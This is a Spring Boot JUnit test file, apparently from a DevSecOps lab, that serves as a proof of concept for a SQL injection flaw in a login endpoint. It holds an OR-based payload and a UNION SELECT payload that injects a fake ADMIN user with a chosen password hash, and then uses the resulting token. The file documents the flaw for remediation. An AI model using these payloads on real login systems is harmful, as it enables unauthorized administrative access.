package com.devsecops.lab1.poc;

import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.security.crypto.password.PasswordEncoder;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import org.springframework.test.web.servlet.request.MockHttpServletRequestBuilder;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * PoC de H-01: la consulta de login se construye concatenando el username.
 * Los tests pasan porque documentan el comportamiento inseguro actual.
 */
@SpringBootTest
@AutoConfigureMockMvc
class SqlInjectionPocTest {

    @Autowired
    private MockMvc mockMvc;

    @Autowired
    private ObjectMapper objectMapper;

    @Autowired
    private PasswordEncoder passwordEncoder;

    @Test
    void orBasedPayloadReturnsARowForANonExistentUser() throws Exception {
        mockMvc.perform(login("noexiste", "x"))
                .andExpect(status().isUnauthorized())
                .andExpect(jsonPath("$.error").value("Usuario no encontrado"));

        mockMvc.perform(login("x' OR '1'='1' --", "x"))
                .andExpect(status().isUnauthorized())
                .andExpect(jsonPath("$.error").value("Contrasena incorrecta"));
    }

    @Test
    void unionPayloadBypassesAuthenticationAndGrantsAdmin() throws Exception {
        String hash = passwordEncoder.encode("Password123!");
        String payload = "x' UNION SELECT CAST(999 AS BIGINT), 'intruso', '" + hash
                + "', 'ADMIN', TRUE, 0, NULL -- ";

        MvcResult result = mockMvc.perform(login(payload, "Password123!"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.user.username").value("intruso"))
                .andExpect(jsonPath("$.user.role").value("ADMIN"))
                .andReturn();

        String token = objectMapper.readTree(result.getResponse().getContentAsString())
                .get("token")
                .asText();

        mockMvc.perform(get("/api/me").header("Authorization", "Bearer " + token))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.username").value("intruso"))
                .andExpect(jsonPath("$.role").value("ADMIN"));
    }

    private MockHttpServletRequestBuilder login(String username, String password) throws Exception {
        String body = objectMapper.writeValueAsString(new LoginBody(username, password));
        return post("/api/login")
                .contentType(MediaType.APPLICATION_JSON)
                .content(body);
    }

    private record LoginBody(String username, String password) {
    }
}
